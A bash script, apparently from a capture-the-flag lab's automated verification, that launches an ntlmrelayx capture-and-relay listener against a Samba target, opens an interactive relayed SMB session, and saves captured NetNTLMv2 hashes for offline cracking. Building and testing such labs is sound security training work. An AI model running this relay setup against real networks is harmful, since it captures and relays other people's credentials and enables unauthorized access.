#!/usr/bin/env bash
# attacker-start-relay.sh — runs ON THE ATTACKER SIDE (ctfbuilder,
# standing in for a player's own attacking machine during automated
# verification). Starts a real ntlmrelayx capture+relay listener --
# the same tool and the same command a player would run against this
# box for real, just with --no-da/--no-dump/--no-acl to skip the
# Active-Directory-oriented post-exploit actions that don't apply to a
# standalone Samba target, and -dh -of to also persist the raw
# NetNTLMv2 response so it can be cracked offline as an alternative to
# (or on top of) the live relay.
set -euo pipefail
TARGET="${1:?usage: attacker-start-relay.sh <target smb url, e.g. smb://127.0.0.1:445> <listen port>}"
LISTEN_PORT="${2:?usage: attacker-start-relay.sh <target smb url> <listen port>}"
VENV=/opt/ntlmrelay-venv

mkdir -p /tmp/relay-loot
rm -f /tmp/relay-loot/*.txt /tmp/capturedhash_ntlmv2 /tmp/relay.log
pkill -9 -f ntlmrelayx.py 2>/dev/null || true
sleep 1

# ntlmrelayx's main thread blocks on sys.stdin.read() to stay alive
# until EOF; under a detached/non-interactive launch stdin is normally
# /dev/null, which is an immediate EOF and makes the whole process
# exit right after startup -- a real gotcha hit while building this
# box. Give it a FIFO whose write end a dummy process holds open
# forever instead, so the read blocks on "no data yet" rather than
# "closed".
mkfifo /tmp/stdin.fifo 2>/dev/null || true
pgrep -f "exec 9>/tmp/stdin.fifo" >/dev/null 2>&1 || \
  setsid bash -c 'exec 9>/tmp/stdin.fifo; sleep infinity' </dev/null >/dev/null 2>&1 &

cd /tmp/relay-loot
setsid "$VENV/bin/ntlmrelayx.py" -t "$TARGET" -smb2support -i --no-da --no-dump --no-acl \
  -dh -of /tmp/capturedhash --smb-port "$LISTEN_PORT" \
  < /tmp/stdin.fifo > /tmp/relay.log 2>&1 &

sleep 2
grep -q "Setting up SMB Server on port $LISTEN_PORT" /tmp/relay.log || {
  echo "ntlmrelayx failed to start -- see /tmp/relay.log" >&2
  cat /tmp/relay.log >&2
  exit 1
}
echo "Relay listener up on port $LISTEN_PORT, targeting $TARGET."
